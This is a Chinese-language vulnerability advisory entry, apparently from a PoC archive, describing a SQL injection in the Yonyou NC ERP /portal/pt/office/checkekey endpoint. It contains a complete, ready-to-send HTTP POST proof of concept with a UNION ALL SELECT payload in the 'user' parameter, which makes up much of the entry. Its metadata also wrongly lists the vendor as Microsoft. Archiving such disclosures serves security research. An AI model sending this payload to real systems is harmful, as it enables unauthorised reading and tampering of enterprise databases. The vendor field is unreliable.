---
title: 用友NC /portal/pt/office/checkekey 接口存在 SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: microsoft
product: 用友NC
published: '2025-01-08'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-8700.html
biupoc_url: https://poc.biu.life/ti/80F_Xgvo5bvS_GSFc-9bjboIaL8J9a5m9SmUtzD6Lc4ZGuiay-Zs9v-k_OBzmd656RBbsKd_5ytNeQjGoHKLr3yqYnzOzvIwme6xF59KV8A3EA3XxQ2RsZ85Utie
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3checkekey%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-37013).md
- https://ddpoc.com/DVB-2025-8700.html
- https://cn-sec.com/archives/3758475.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-49423
- https://cn-sec.com/archives/3616878.html
---

# 用友NC /portal/pt/office/checkekey 接口存在 SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/80F_Xgvo5bvS_GSFc-9bjboIaL8J9a5m9SmUtzD6Lc4ZGuiay-Zs9v-k_OBzmd656RBbsKd_5ytNeQjGoHKLr3yqYnzOzvIwme6xF59KV8A3EA3XxQ2RsZ85Utie) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2025-01-08
- **PoC 状态**：Public

## 描述

用友NC是一款企业级ERP软件。作为一种信息化管理工具，用友NC提供了一系列业务管理模块，包括财务会计、采购管理、销售管理、物料管理、生产计划和人力资源管理等，帮助企业实现数字化转型和高效管理。用友NC /portal/pt/office/checkekey接口存在SQL注入漏洞，攻击者可以通过该漏洞执行任意SQL语句，获取数据库中的敏感信息，甚至可能导致数据库被篡改或破坏。

## PoC

```http
POST /portal/pt/office/checkekey?pageId=login HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0
Accept: */*
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Connection: close

user=1' UNION ALL SELECT NULL,CHR(113)||CHR(113)||CHR(112)||CHR(122)||CHR(113)||CHR(80)||CHR(103)||CHR(106)||CHR(122)||CHR(81)||CHR(70)||CHR(74)||CHR(104)||CHR(106)||CHR(107)||CHR(100)||CHR(74)||CHR(105)||CHR(114)||CHR(88)||CHR(73)||CHR(112)||CHR(81)||CHR(101)||CHR(119)||CHR(116)||CHR(79)||CHR(71)||CHR(78)||CHR(115)||CHR(65)||CHR(111)||CHR(70)||CHR(103)||CHR(85)||CHR(71)||CHR(83)||CHR(101)||CHR(65)||CHR(71)||CHR(90)||CHR(114)||CHR(87)||CHR(78)||CHR(107)||CHR(113)||CHR(106)||CHR(98)||CHR(112)||CHR(113),NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM DUAL-- twnX&ekey=1
```

独立文件：[`pocs/2025/2025_用友nc-portal-pt-office-checkekey-接口存在-sql-注入漏洞.http`](../../pocs/2025/2025_用友nc-portal-pt-office-checkekey-接口存在-sql-注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-8700.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3checkekey%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-37013).md
- https://ddpoc.com/DVB-2025-8700.html
- https://cn-sec.com/archives/3758475.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-49423
- https://cn-sec.com/archives/3616878.html
